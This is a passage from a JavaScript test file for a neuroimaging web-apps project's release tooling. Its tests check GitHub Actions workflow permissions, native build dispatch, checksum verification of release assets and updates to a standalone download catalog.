  assert.ok(announce.steps.some((step) => step.uses?.startsWith('actions/download-artifact@') && step.with?.pattern === 'published-suite-*'), 'announce downloads only succeeded suite receipts');
  const dispatchStep = announce.steps.find((step) => (step.run || '').includes(CATALOG_DISPATCH));
  assert.ok(dispatchStep, 'announce dispatches standalone-catalog once for all succeeded suites');
});

test('a release.json from before exes/node-cli lists its targets without install commands', async () => {
  // SYNcro's release.json before 0.4 had this shape; topofit stands in, since SYNcro is now a Rust release.
  const legacy = nativeReleases(new Map([['topofit', { packageDir: 'packages/topofit', spec: { targets: { 'linux-x64': { archive: 'tar.gz' } } }, legacy: true }]]));
  const names = ['topofit-0.3.20260915-linux-x64.tar.gz'];
  const catalog = { apps: { topofit: { downloads: [] } } };
  applyCatalogUpdate(catalog, await update(catalog, verifiedRelease(names, 'topofit-v0.3.20260915'), legacy, 'topofit@0.3.20260915'));
  assert.equal(catalog.apps.topofit.downloads[0].platform, 'linux-x64');
  assert.equal(catalog.apps.topofit.downloads[0].command, undefined);
});

test('release tags name the app and version; specs are read from the tag itself', async () => {
  assert.deepEqual(releaseFromTag('white-matter-lesions-v0.2.20261006'), { id: 'white-matter-lesions', version: '0.2.20261006' });
  assert.equal(releaseFromTag('webapps-v0.10.20260918-desktop'), null);
  const current = await portableSpecs();
  const committed = portableSpecsAt('HEAD');
  assert.deepEqual([...committed.keys()].sort(), [...current.keys()].sort());
  for (const [app, { packageDir, spec: found }] of committed) {
    assert.equal(found.app, app);
    assert.match(packageDir, /^packages\//);
  }
  assert.equal(committed.get('topofit').packageDir, 'packages/topofit');
  const natives = nativeReleases(current);
  assert.deepEqual(natives.get('synthseg').map((source) => [source.workflow, source.targets]), [['synthseg-native.yml', ['macos-arm64']], ['synthseg-portable.yml', ['linux-x64', 'windows-x64']]]);
  const catalog = JSON.parse(await readFile(new URL('../registry/standalone.json', import.meta.url), 'utf8'));
  // The catalog workflow republishes this entry on every release, so read the version from it.
  const macos = catalog.apps.synthseg.downloads.find((download) => download.platform === 'macos-arm64');
  assert.ok(catalogReleases(catalog, natives).some(({ id, version }) => id === 'synthseg' && version === macos.version), 'a refresh still finds the Rust macOS installer');
});

// Runs scripts/dispatch-native-release.mjs with a stand-in gh that reports a published release
// lacking native files and no active workflow runs, and records each workflow dispatch.
async function dispatchedBy(app, tag) {
  const bin = await mkdtemp(join(tmpdir(), 'dispatch-native-release-'));
  try {
    const log = join(bin, 'calls');
    const stub = stubCommand(bin, 'gh', `
const fs = require('node:fs');
const args = process.argv.slice(2);
if (args[0] === 'api' && args[1].includes('/releases/tags/')) {
  process.stdout.write(JSON.stringify({ id: 1, draft: false, target_commitish: '${'a'.repeat(40)}', assets: [] }));
} else if (args[0] === 'api' && args[1].includes('/actions/workflows/')) {
  process.stdout.write(JSON.stringify({ workflow_runs: [] }));
} else {
  fs.appendFileSync(${JSON.stringify(log)}, args.join(' ') + '\\n');
}
`);
    execFileSync(process.execPath, [fileURLToPath(new URL('../scripts/dispatch-native-release.mjs', import.meta.url)), app, tag], { env: { ...process.env, ...stub }, stdio: 'pipe' });
    return (await readFile(log, 'utf8').catch(() => '')).split('\n').filter(Boolean);
  } finally {
    await rm(bin, { recursive: true, force: true });
  }
}

test('an app release starts every native command line build, Rust or portable, which then publishes to the catalog', async () => {
  const release = await workflow('release.yml');
  assert.equal(release.permissions.actions, undefined, 'only the release job may dispatch workflows');
  assert.deepEqual(release.jobs.release.permissions, { contents: 'write', actions: 'write' });
  const steps = release.jobs.release.steps;
  const start = steps.find((step) => step.name === 'Start the signed native build');
  assert.match(start.run, /node scripts\/dispatch-native-release\.mjs "\$APP" "\$\{APP\}-v\$\{VERSION\}"/);
  const install = steps.findIndex((step) => step.run === 'pnpm install --frozen-lockfile');
  assert.ok(install >= 0 && install < steps.indexOf(start), 'the dispatch script needs installed dependencies (yaml)');
  const natives = nativeReleases(await portableSpecs());
  assert.deepEqual(['greedy', 'synthseg', 'synthsr'].filter((app) => natives.get(app)?.some((source) => !source.portable)), ['greedy', 'synthseg', 'synthsr']);
  const expectedRepo = process.env.GITHUB_REPOSITORY || 'neurodesk/webapps';
  for (const [app, all] of natives) {
    const sources = all.filter((source) => !source.external);
    const tag = `${app}-v0.1.20261014`;
    assert.deepEqual(await dispatchedBy(app, tag), sources.map((source) => `workflow run ${source.workflow} --repo ${expectedRepo} --ref ${tag} -f ${source.publishInput}=true`), `${app}: the app release starts each of its sources at its tag`);
    for (const native of sources) {
      const flow = await workflow(native.workflow);
      assert.equal(flow.on.workflow_dispatch.inputs[native.publishInput].type, 'boolean', `${app}: dispatched with ${native.publishInput}`);
      if (native.portable) {
        const job = flow.jobs.portable;
        assert.equal(job.uses, './.github/workflows/node-cli-portable.yml', `${app}: uses the shared packager`);
        assert.equal(job.with.package, native.packageDir);
        assert.equal(job.with.publish_release, `\${{ github.event_name == 'workflow_dispatch' && inputs.${native.publishInput} }}`);
        assert.equal(job.permissions.contents, 'write');
        continue;
      }
      // A Rust source names its release from its Cargo.toml (Greedy from the app), which the release
      // tooling keeps at the app's version, so it attaches to the very tag the app release created.
      assert.ok(EMBEDDED_VERSION_SITES[app].some((site) => site.file === `exes/${app}/Cargo.toml`), `${app}: Cargo.toml follows the app version`);
      const job = flow.jobs.release;
      assert.equal(job.if, `github.event_name == 'workflow_dispatch' && inputs.${native.publishInput}`);
      const target = job.steps.find((step) => step.id === 'target').run;
      assert.match(target, new RegExp(`tag="${app}-v\\$version"`), `${app}: targets the app release tag`);
      assert.match(target, /node (?:"\$RUNNER_TEMP\/release-tools\/)?scripts\/release-upload\.mjs"? --check-target/, `${app}: verifies published target release via retry-safe REST client`);
      assert.doesNotMatch(target, /gh release view|isDraft|isPrerelease/, `${app}: does not use gh release view or wait for a draft`);
      assert.ok(target.includes('test "$(git rev-parse "$tag^{commit}")" = "$GITHUB_SHA"'), `${app}: builds exactly the tagged commit`);
      assert.ok(target.includes(`echo "release=${app}@$version"`));
      assert.doesNotMatch(JSON.stringify(job.steps), /--clobber/, `${app}: never clobbers published release assets`);
      assert.equal(job.steps.at(-1).run, CATALOG_DISPATCH, `${app}: its release job announces the archives`);
    }
  }
  const shared = await workflow('node-cli-portable.yml');
  assert.equal(shared.jobs.release.steps.at(-1).run, CATALOG_DISPATCH);
  assert.ok(shared.jobs.release.steps.find((step) => step.id === 'target').run.includes('echo "release='));
  // CI runs this file through `pnpm test:contracts`, which takes every test/*.test.mjs it does not exclude.
  const ci = await workflow('ci.yml');
  const contracts = JSON.parse(await readFile(new URL('../package.json', import.meta.url), 'utf8')).scripts['test:contracts'];
  assert.match(contracts, /test\/\*\.test\.mjs/);
  assert.doesNotMatch(contracts, /standalone-release-automation/);
  assert.ok(Object.values(ci.jobs).some((job) => job.steps?.some((step) => step.run === 'pnpm test:contracts')));
});

test('the scheduled run picks the newest release of each app with archives the catalog does not link yet', () => {
  const release = (version, names, extra = {}) => ({ ...verifiedRelease(names.map((name) => name.replace('0.2.20261006', version)), `tool-v${version}`), ...extra });
  const catalog = (urls) => ({ apps: { tool: { downloads: urls.map((url) => ({ kind: 'cli', url })) } } });
  const listed = release('0.2.20261006', archives);
  const newer = release('0.2.20261008', archives);
  const urls = listed.assets.map((item) => item.browser_download_url);
  assert.deepEqual(unlistedReleases(catalog(urls), [newer, listed], portable), [{ id: 'tool', version: '0.2.20261008' }]);
  assert.deepEqual(unlistedReleases(catalog(newer.assets.map((item) => item.browser_download_url)), [newer, listed], portable), []);
  // Partially linked shared-tag release (e.g. one source landed, another dropped): still discovered.
  assert.deepEqual(unlistedReleases(catalog([newer.assets[0].browser_download_url]), [newer, listed], portable), [{ id: 'tool', version: '0.2.20261008' }]);
  const skipped = [release('0.2.20261009', archives, { draft: true }), release('0.2.20261010', archives, { prerelease: true }), release('0.2.20261011', [])];
  assert.deepEqual(unlistedReleases(catalog(urls), [...skipped, listed], portable), [], 'drafts, prereleases and releases without archives wait');
  assert.deepEqual(unlistedReleases({ apps: {} }, [newer], portable), [], 'only apps the catalog lists');
  // The scheduled catch-up also discovers newer desktop suite releases with standalone-catalog.json.
  const suiteRel = suiteReleases('0.29.20261015').releases['webapps-v0.29.20261015'];
  assert.deepEqual(unlistedReleases({ apps: {}, suites: { neuro: { version: '0.28.20261014' } } }, [suiteRel], portable, suites), [{ id: 'webapps', version: '0.29.20261015' }]);
  assert.deepEqual(unlistedReleases({ apps: {}, suites: { neuro: { version: '0.29.20261015' } } }, [suiteRel], portable, suites), []);
});

test('the catalog workflow computes without write access and publishes without running dependencies', async () => {
  const flow = await workflow('standalone-catalog.yml');
  assert.deepEqual(flow.on.repository_dispatch, { types: ['standalone-catalog'] });
  assert.deepEqual(flow.on.release, { types: ['released'] });
  assert.ok(flow.on.schedule?.length, 'a schedule catches up updates that failed');
  assert.match(flow.jobs.compute.steps.find((step) => step.id === 'update').run, /repository_dispatch\)[\s\S]*node scripts\/catalog-update\.mjs --out update\.json --partial-ok -- "\$\{rels\[@\]\}"/);
  assert.match(flow.jobs.compute.steps.find((step) => step.id === 'update').run, /schedule\) node scripts\/catalog-update\.mjs --out update\.json --missing/);
  assert.equal(flow.concurrency, undefined, 'a concurrency group would drop queued catalog updates');
  assert.deepEqual(flow.permissions, { contents: 'read' });
  const compute = flow.jobs.compute;
  assert.equal(compute.permissions, undefined);
  assert.equal(compute.steps.find((step) => step.uses?.startsWith('actions/checkout@')).with['persist-credentials'], false);
  assert.ok(compute.steps.some((step) => step.run?.includes('node --test test/standalone.test.mjs')));
  const publish = flow.jobs.publish;
  assert.deepEqual(publish.permissions, { contents: 'write', actions: 'read' });
  assert.equal(publish.steps.find((step) => step.uses?.startsWith('actions/checkout@')).with['persist-credentials'], false);
  assert.ok(!publish.steps.some((step) => step.uses?.startsWith('pnpm/') || /\b(pnpm|npm) (install|ci)\b/.test(step.run || '')), 'no dependency code runs with the write token');
  assert.ok(publish.steps.some((step) => step.run?.includes('git push --quiet "$remote" HEAD:main')));
  const commit = publish.steps.find((step) => step.run?.includes('git commit')).run.split('\n').map((line) => line.trim());
  const verify = commit.indexOf('node scripts/verify-catalog-update.mjs "$UPDATE"');
  assert.ok(verify >= 0 && verify < commit.findIndex((line) => line.startsWith('git commit')), 'every commit attempt first re-reads the releases');
  assert.ok(commit.indexOf('node scripts/apply-catalog-update.mjs "$UPDATE"') < verify);
  assert.equal(publish.steps.find((step) => step.id === 'commit').env.GH_TOKEN, '${{ github.token }}');
  const validation = commit.indexOf('source scripts/validate-catalog-commit.sh');
  assert.ok(validation > commit.findIndex((line) => line.startsWith('git commit')));
  assert.ok(validation < commit.indexOf('PARTIAL_OK=0 node scripts/verify-catalog-update.mjs "$UPDATE"'));
  assert.ok(commit.indexOf('git diff --exit-code HEAD') < commit.findIndex((line) => line.includes('HEAD:main')));
  assert.ok(commit.indexOf('cleanup_catalog_ref') > commit.findIndex((line) => line.includes('HEAD:main')));
  assert.ok(commit.some((line) => line.includes('cp registry/scanner-releases.json "$BASE_SCANNER_PINS"')), 'publish saves base scanner pins for partial-ok rollback');
  assert.ok(commit.some((line) => line.includes('registry/standalone.json registry/scanner-releases.json')), 'publish commits both standalone.json and scanner-releases.json atomically');
  assert.equal(publish.concurrency, undefined);
  assert.equal(publish.outputs.pushed, '${{ steps.commit.outputs.pushed }}');
  const refresh = flow.jobs.refresh;
  assert.equal(refresh.needs, 'publish');
  assert.equal(refresh.if, "needs.publish.outputs.pushed == 'true'");
  assert.equal(refresh.concurrency['cancel-in-progress'], false);
  const group = (event, id) => refresh.concurrency.group.replace(/\$\{\{(.*?)\}\}/g, (_, expr) =>
    runInNewContext(expr, { github: { event_name: event, run_id: id } }));
  assert.equal(group('release', 1), group('repository_dispatch', 2));
  assert.notEqual(group('release', 1), group('schedule', 3));
  assert.notEqual(group('schedule', 3), group('schedule', 4));
  assert.deepEqual(refresh.permissions, { contents: 'write', actions: 'write' });
  assert.equal(refresh.env.GH_REPO, '${{ github.repository }}');
  assert.ok(refresh.steps.every((step) => !step.uses));
  assert.match(refresh.steps[0].run, /event_type=scanner-catalog/);
  assert.equal(refresh.steps.at(-1).if, '${{ !cancelled() }}');
  assert.equal(refresh.steps.at(-1).run, 'gh workflow run deploy-pages.yml --ref main -f catalog_refresh=true');
});

test('the scripts release jobs run without installing dependencies import only Node built-ins', async () => {
  const pending = ['../scripts/dispatch-native-release.mjs', '../scripts/release-upload.mjs', '../scripts/apply-catalog-update.mjs', '../scripts/verify-catalog-update.mjs', '../scripts/check-native-receipts.mjs', '../scripts/verify-compute-release.mjs', '../scripts/compute-release-notes.mjs'].map((path) => new URL(path, import.meta.url));
  const seen = new Set();
  while (pending.length) {
    const url = pending.pop();
    if (seen.has(url.href)) continue;
    seen.add(url.href);
    const source = await readFile(url, 'utf8');
    for (const [, specifier] of source.matchAll(/^import [^'"]*['"]([^'"]+)['"]/gm)) {
      if (specifier.startsWith('.')) pending.push(new URL(specifier, url));
      else assert.match(specifier, /^node:/, `${url.pathname} imports ${specifier}, which the release job does not install`);
    }
  }
  assert.ok(seen.size >= 7);
});

test('an external release is linked from its pins, never imported or dispatched here', async () => {
  const external = { app: 'tool', repository: 'owner/tool', tag: 'v1.0.20261030', version: '1.0.20261030', targets: { 'linux-x64': { archive: 'tar.gz', executable: 'tool' } } };
  const natives = nativeReleases(new Map([['tool', { packageDir: 'packages/tool', spec: external }]]));
  assert.deepEqual(natives.get('tool').map((source) => [source.external, source.workflow]), [[true, null]]);
  const catalog = { apps: { tool: { downloads: [{ kind: 'cli', platform: 'linux-x64', version: '1.0.20261030' }] } } };
  assert.deepEqual(catalogReleases(catalog, natives), [], 'a catalog refresh fetches nothing for it');
  await assert.rejects(update(catalog, verifiedRelease(['tool-1.0.20261030-linux-x64.tar.gz'], 'tool-v1.0.20261030'), natives, 'tool@1.0.20261030'), /ships no native command line built here/);
  const greedy = new Map([['greedy', { packageDir: 'packages/tool', spec: { ...external, app: 'greedy' } }]]);
  assert.throws(() => nativeReleases(greedy), /linux-x64 claimed by both greedy-native\.yml and owner\/tool/);
});

function computeRelease(version, { digit = 'd', size = 12345, draft = false, prerelease = false } = {}) {
  const archive = computeServerArchiveName(version);
  const checksum = `${archive}.sha256`;
  const metadata = computeServerMetadataName(version);
  const tag = `${COMPUTE_SERVER_ID}-v${version}`;
  const url = (name) => `https://github.com/neurodesk/webapps/releases/download/${tag}/${name}`;
  const sha256 = digit.repeat(64);
  return {
    tag,
    sha256,
    release: {
      tag_name: tag,
      draft,
      prerelease,
      assets: [
        { name: archive, digest: `sha256:${sha256}`, size, browser_download_url: url(archive) },
        { name: checksum, digest: `sha256:${'e'.repeat(64)}`, size: 114, browser_download_url: url(checksum) },
        { name: metadata, digest: `sha256:${'f'.repeat(64)}`, size: 400, browser_download_url: url(metadata) },
      ],
    },
    fetchText: async (targetUrl) => {
      if (targetUrl.endsWith('.sha256')) return `${sha256}  ${archive}\n`;
      if (targetUrl.endsWith('.json')) return JSON.stringify({ schemaVersion: 1, version, platform: 'linux-x64', archive, bytes: size, sha256 });
      throw new Error(`Unexpected URL ${targetUrl}`);
    },
  };
}

test('a verified neurodesk-compute release updates every neurodesk-compute app, preserves preview/newer entries, and rejects tampered assets', async () => {
  const v4 = computeRelease('0.4.20261218');
  const catalog = {
    apps: {
      nesvor: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, documentation: 'https://github.com/neurodesk/webapps/tree/main/exes/compute-server', download: { version: '0.1.20260930', url: 'https://github.com/neurodesk/webapps/releases/download/nesvor-v0.3.20260930/neurodesk-compute-0.1.20260930-linux-x64.tar.gz' } } },
      'cryo-em': { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, runner: 'slurm', documentation: 'https://github.com/neurodesk/webapps/tree/main/exes/compute-server' } },
      histo2mri: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, tool: 'histo2mri', gpu: 'optional', documentation: 'https://github.com/neurodesk/webapps/tree/main/exes/compute-server', download: { version: '0.5.20261220', url: 'https://github.com/neurodesk/webapps/releases/download/neurodesk-compute-v0.5.20261220/neurodesk-compute-0.5.20261220-linux-x64.tar.gz' } } },
      'easy-mp2rage': { downloads: [], pacsGateway: { name: COMPUTE_SERVER_ID, outputFamilies: ['derivedMR'], documentation: 'https://github.com/neurodesk/webapps/tree/main/exes/compute-server', download: { version: '0.3.20261111', url: 'https://github.com/neurodesk/webapps/releases/download/neurodesk-compute-v0.3.20261111/neurodesk-compute-0.3.20261111-linux-x64.tar.gz' } } },
      'brain-extraction': { downloads: [], pacsGateway: { name: COMPUTE_SERVER_ID, outputFamilies: ['seg', 'sr'], documentation: 'https://github.com/neurodesk/webapps/tree/main/exes/compute-server' } },
      previewApp: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, documentation: 'https://github.com/neurodesk/webapps/tree/main/exes/compute-server', download: { preview: true, filename: 'neurodesk-compute-0.1.20260921-linux-x64.tar.gz', url: '/previewApp/downloads/neurodesk-compute-0.1.20260921-linux-x64.tar.gz', checksumUrl: '/previewApp/downloads/neurodesk-compute-0.1.20260921-linux-x64.tar.gz.sha256', bytes: 100, sha256: 'a'.repeat(64) } } },
      previewPacs: { downloads: [], pacsGateway: { name: COMPUTE_SERVER_ID, outputFamilies: ['derivedMR'], documentation: 'https://github.com/neurodesk/webapps/tree/main/exes/compute-server', download: { preview: true, filename: 'neurodesk-compute-0.1.20260921-linux-x64.tar.gz', url: '/previewPacs/downloads/neurodesk-compute-0.1.20260921-linux-x64.tar.gz', checksumUrl: '/previewPacs/downloads/neurodesk-compute-0.1.20260921-linux-x64.tar.gz.sha256', bytes: 100, sha256: 'a'.repeat(64) } } },
    },
  };
  const changes = await catalogUpdate(catalog, parseReleases(['neurodesk-compute@0.4.20261218']), {
    fetchRelease: async () => v4.release,
    fetchText: v4.fetchText,
    nativeAt: () => new Map(),
  });
  assert.equal(changes.length, 1);
  assert.equal(changes[0].computeServer.filename, 'neurodesk-compute-0.4.20261218-linux-x64.tar.gz');
  await checkUpdateAssets(changes, async () => v4.release);
  applyCatalogUpdate(catalog, changes);
  assert.equal(catalog.apps.nesvor.computeServer.download.version, '0.4.20261218');
  assert.equal(catalog.apps['cryo-em'].computeServer.download.sha256, v4.sha256);
  assert.equal(catalog.apps.histo2mri.computeServer.download.version, '0.5.20261220', 'a newer listed compute server is kept over an older update');
  assert.equal(catalog.apps['easy-mp2rage'].pacsGateway.download.version, '0.4.20261218', 'pacsGateway download is updated on server release');
  assert.equal(catalog.apps['brain-extraction'].pacsGateway.download.sha256, v4.sha256, 'missing pacsGateway download is populated on server release');
  assert.equal(catalog.apps.previewApp.computeServer.download.preview, true, 'a preview compute download is untouched');
  assert.equal(catalog.apps.previewPacs.pacsGateway.download.preview, true, 'a preview PACS gateway download is untouched');

  await assert.rejects(
    checkUpdateAssets(changes, async () => computeRelease('0.4.20261218', { digit: '9' }).release),
    /no longer serves the bytes/,
  );
  await assert.rejects(
    catalogUpdate(catalog, parseReleases(['neurodesk-compute@0.4.20261218']), {
      fetchRelease: async () => computeRelease('0.4.20261218', { draft: true }).release,
      fetchText: v4.fetchText,
      nativeAt: () => new Map(),
    }),
    /not released yet/,
  );
  await assert.rejects(
    catalogUpdate(catalog, parseReleases(['neurodesk-compute@0.4.20261218']), {
      fetchRelease: async () => v4.release,
      fetchText: async (targetUrl) => (targetUrl.endsWith('.sha256') ? `${'0'.repeat(64)}  ${computeServerArchiveName('0.4.20261218')}\n` : v4.fetchText(targetUrl)),
      nativeAt: () => new Map(),
    }),
    /does not match GitHub's archive digest/,
  );
  await assert.rejects(
    catalogUpdate(catalog, parseReleases(['neurodesk-compute@0.4.20261218']), {
      fetchRelease: async () => v4.release,
      fetchText: async (targetUrl) => (targetUrl.endsWith('.json') ? JSON.stringify({ version: '0.4.20261218', platform: 'linux-x64', archive: computeServerArchiveName('0.4.20261218'), bytes: 999, sha256: v4.sha256 }) : v4.fetchText(targetUrl)),
      nativeAt: () => new Map(),
    }),
    /does not match the released archive/,
  );
  assert.throws(
    () => applyCatalogUpdate({ apps: { plain: { downloads: [] } } }, changes),
    /no app in the Standalone catalog uses neurodesk-compute/,
  );
  await assert.rejects(
    catalogUpdate({ apps: { previewOnly: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, download: { preview: true } } } } }, parseReleases(['neurodesk-compute@0.4.20261218']), {
      fetchRelease: async () => v4.release,
      fetchText: v4.fetchText,
      nativeAt: () => new Map(),
    }),
    /no app in the Standalone catalog uses neurodesk-compute/,
  );
});

test('unlistedReleases discovers newer or missing neurodesk-compute releases once published', () => {
  const older = computeRelease('0.3.20261111').release;
  const newer = computeRelease('0.4.20261218').release;
  const draft = computeRelease('0.5.20261220', { draft: true }).release;
  const missingJson = { ...computeRelease('0.6.20261221').release, assets: computeRelease('0.6.20261221').release.assets.filter((item) => !item.name.endsWith('.json')) };
  const missingSha = { ...computeRelease('0.6.20261222').release, assets: computeRelease('0.6.20261222').release.assets.filter((item) => !item.name.endsWith('.sha256')) };
  const archiveUrl = newer.assets[0].browser_download_url;
  const staleCatalog = {
    apps: {
      nesvor: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, download: { version: '0.3.20261111', url: older.assets[0].browser_download_url } } },
      histo2mri: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, download: { version: '0.4.20261218', url: archiveUrl } } },
    },
  };
  assert.deepEqual(unlistedReleases(staleCatalog, [draft, missingJson, missingSha, newer, older], new Map()), [{ id: COMPUTE_SERVER_ID, version: '0.4.20261218' }]);
  const relinkCatalog = {
    apps: {
      nesvor: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, download: { version: '0.4.20261218', url: 'https://github.com/neurodesk/webapps/releases/download/nesvor-v0.4.20261218/neurodesk-compute-0.4.20261218-linux-x64.tar.gz' } } },
    },
  };
  assert.deepEqual(unlistedReleases(relinkCatalog, [newer], new Map()), [{ id: COMPUTE_SERVER_ID, version: '0.4.20261218' }]);
  assert.deepEqual(unlistedReleases({ apps: { plain: { downloads: [] } } }, [newer], new Map()), []);
  const currentCatalog = {
    apps: {
      nesvor: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, download: { version: '0.4.20261218', url: archiveUrl } } },
      histo2mri: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, download: { version: '0.4.20261218', url: archiveUrl } } },
      'easy-mp2rage': { downloads: [], pacsGateway: { name: COMPUTE_SERVER_ID, download: { version: '0.4.20261218', url: archiveUrl } } },
    },
  };
  assert.deepEqual(unlistedReleases(currentCatalog, [draft, missingJson, missingSha, newer, older], new Map()), []);
  const stalePacsOnly = {
    apps: {
      nesvor: { downloads: [], computeServer: { name: COMPUTE_SERVER_ID, download: { version: '0.4.20261218', url: archiveUrl } } },
      'brain-extraction': { downloads: [], pacsGateway: { name: COMPUTE_SERVER_ID, download: { version: '0.3.20261111', url: older.assets[0].browser_download_url } } },
    },
  };
  assert.deepEqual(unlistedReleases(stalePacsOnly, [newer, older], new Map()), [{ id: COMPUTE_SERVER_ID, version: '0.4.20261218' }]);
});

test('verifyComputeReleaseDir checks archive bytes against .sha256 and .json before release creation', async () => {
  const dir = await mkdtemp(join(process.env.TMPDIR || tmpdir(), 'verify-compute-'));
  try {
    const version = '0.4.20261218';
    const archive = computeServerArchiveName(version);
    const content = Buffer.from('synthetic-compute-tarball');
    const sha256 = createHash('sha256').update(content).digest('hex');
    await writeFile(join(dir, archive), content);
    await writeFile(join(dir, `${archive}.sha256`), `${sha256}  ${archive}\n`);
    await writeFile(join(dir, computeServerMetadataName(version)), JSON.stringify({ schemaVersion: 1, version, platform: 'linux-x64', archive, bytes: content.length, sha256 }));
    const verified = await verifyComputeReleaseDir(dir, version);
    assert.deepEqual(verified, { archiveName: archive, checksumName: `${archive}.sha256`, metadataName: computeServerMetadataName(version), bytes: content.length, sha256 });
    await writeFile(join(dir, `${archive}.sha256`), `${'0'.repeat(64)}  ${archive}\n`);
    await assert.rejects(verifyComputeReleaseDir(dir, version), /checksum does not match/);
    await writeFile(join(dir, `${archive}.sha256`), `${sha256}  ${archive}\n`);
    await writeFile(join(dir, computeServerMetadataName(version)), JSON.stringify({ schemaVersion: 1, version, platform: 'linux-x64', archive, bytes: content.length + 1, sha256 }));
    await assert.rejects(verifyComputeReleaseDir(dir, version), /metadata does not match/);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('compute-server-native publishes new versions automatically on main and announces them to standalone-catalog', async () => {
  const flow = await workflow('compute-server-native.yml');
  assert.equal(flow.on.workflow_dispatch.inputs.publish_release.type, 'boolean');
  assert.ok(flow.on.pull_request.paths.includes('scripts/compute-release-notes.mjs'), 'PR filter includes compute-release-notes.mjs');
  assert.ok(flow.on.push.paths.includes('scripts/compute-release-notes.mjs'), 'push filter includes compute-release-notes.mjs');
  const draft = flow.jobs['draft-release'];
  assert.equal(draft.if, "github.event_name == 'workflow_dispatch' && inputs.draft_release && !inputs.publish_release");
  assert.ok(!draft.steps.some((step) => step.uses?.startsWith('pnpm/') || /\b(pnpm|npm) (install|ci)\b/.test(step.run || '')), 'draft-release runs no dependency code with the write token');
  const draftStep = draft.steps.find((step) => step.name === 'Create draft release');
  assert.ok(draftStep.run.includes('node scripts/compute-release-notes.mjs "$version" --out release-notes.md'), 'draft-release reads release notes from the single source');
  assert.doesNotMatch(draftStep.run, /<<\s*'?NOTES'?/, 'draft-release does not duplicate inline release notes');
  const release = flow.jobs.release;
  assert.equal(release.if, "needs.build.result == 'success' && github.ref == 'refs/heads/main' && (github.event_name == 'push' || github.event_name == 'schedule' || (github.event_name == 'workflow_dispatch' && inputs.publish_release))");
  assert.deepEqual(release.concurrency, {
    group: 'compute-server-release',
    queue: 'max',
    'cancel-in-progress': false,
  });
  assert.deepEqual(draft.concurrency, release.concurrency, 'draft-release serializes in the same concurrency group as release');
  assert.deepEqual(release.permissions, { contents: 'write' });
  assert.equal(release.steps.find((step) => step.uses?.startsWith('actions/checkout@')).with['persist-credentials'], false);
  assert.ok(!release.steps.some((step) => step.uses?.startsWith('pnpm/') || /\b(pnpm|npm) (install|ci)\b/.test(step.run || '')), 'no dependency code runs with the write token');
  const targetStep = release.steps.find((step) => step.id === 'target');
  assert.match(targetStep.run, /node scripts\/release-upload\.mjs --check-compute-target/, 'checks published release, drafts and git tag through retry-safe REST client');
  assert.match(targetStep.run, /--target "\$GITHUB_SHA"/, 'checks tag commit against GITHUB_SHA');
  assert.match(targetStep.run, /--event "\$EVENT_NAME"/, 'passes trigger event to target check');
  assert.match(targetStep.run, /--github-output/, 'writes publish output cleanly');
  const publishStep = release.steps.find((step) => step.name === 'Verify and publish release');
  assert.ok(publishStep.run.includes('node scripts/verify-compute-release.mjs release-assets "$VERSION"'));
  assert.ok(publishStep.run.includes('node scripts/compute-release-notes.mjs "$VERSION" --out release-notes.md'), 'release reads release notes from the single source');
  assert.doesNotMatch(publishStep.run, /<<\s*'?NOTES'?/, 'release does not duplicate inline release notes');
  assert.match(publishStep.run, /node scripts\/release-upload\.mjs/, 'publishes through fresh-draft-by-ID route');
  assert.ok(publishStep.run.includes('--not-latest'));
  assert.ok(publishStep.run.includes('--mark-auto-draft'));
  assert.ok(publishStep.run.includes('--respect-deliberate-drafts'));
  assert.ok(publishStep.run.includes('--no-complete-published'));
  assert.doesNotMatch(publishStep.run, /gh release create|--clobber/);
  assert.equal(release.steps.at(-1).run, CATALOG_DISPATCH);
  const catalogUpdateSource = await readFile(new URL('../scripts/catalog-update.mjs', import.meta.url), 'utf8');
  assert.match(catalogUpdateSource, /releaseFromTag\(values\.tag\)\?\.id === COMPUTE_SERVER_ID/, 'catalog-update --tag accepts neurodesk-compute release events');
});

test('automatic scanner platform discovery, zero-trust publish verification, reconciliation and partial-ok rollback', async () => {
  assert.deepEqual(
    parseCatalogReleaseArguments(['n4@0.8.20261219', 'pride@v0.4.4', 'signaworks@v0.3.3']),
    [
      { id: 'n4', version: '0.8.20261219' },
      { id: 'pride', version: 'v0.4.4', scannerPlatform: true },
      { id: 'signaworks', version: 'v0.3.3', scannerPlatform: true },
    ],
  );
  assert.throws(() => parseCatalogReleaseArguments(['pride@0.4.4']), /Expected app@/);

  const basePins = {
    schema_version: 1,
    platforms: {
      pride: {
        vendor: 'Philips',
        platform: 'PRIDE',
        repository: 'neurodesk/pride',
        tag: 'v0.4.4',
        guideUrl: 'https://github.com/neurodesk/pride#readme',
        aliases: { qsmxt: { app: 'qsmbly', label: 'QSMxT', relationship: 'related' } },
        skip: { probe: 'diag', 'qiba-msk': 'unlisted' },
        packages: {
          qsmxt: {
            app: 'qsmbly',
            label: 'QSMxT',
            relationship: 'related',
            distribution: 'bundle',
            platform: 'windows-x64',
            asset: 'neurodesk-pride-qsmxt-v0.4.4-windows-x64.zip',
            sha256: '1'.repeat(64),
            bytes: 200,
            command: 'Expand-Archive -Path .\\neurodesk-pride-qsmxt-v0.4.4-windows-x64.zip -DestinationPath .',
          },
        },
      },
      signaworks: {
        vendor: 'GE HealthCare',
        platform: 'SIGNAWorks',
        repository: 'neurodesk/gedataapps',
        tag: 'v0.3.3',
        guideUrl: 'https://github.com/neurodesk/gedataapps#readme',
        aliases: { qsmxt: { app: 'qsmbly', label: 'QSMxT', relationship: 'related' } },
        skip: { probe: 'diag', 'qiba-msk': 'unlisted' },
        adapter: {
          platform: 'linux-x64',
          asset: 'neurodesk-gedataapps-adapter-v0.3.3-linux-x64.tar.gz',
          sha256: '2'.repeat(64),
          bytes: 300,
          command: 'tar -xzf neurodesk-gedataapps-adapter-v0.3.3-linux-x64.tar.gz\ncd neurodesk-gedataapps-adapter-v0.3.3-linux-x64\nsudo ./install.sh',
        },
        packages: {
          qsmxt: {
            app: 'qsmbly',
            label: 'QSMxT',
            relationship: 'related',
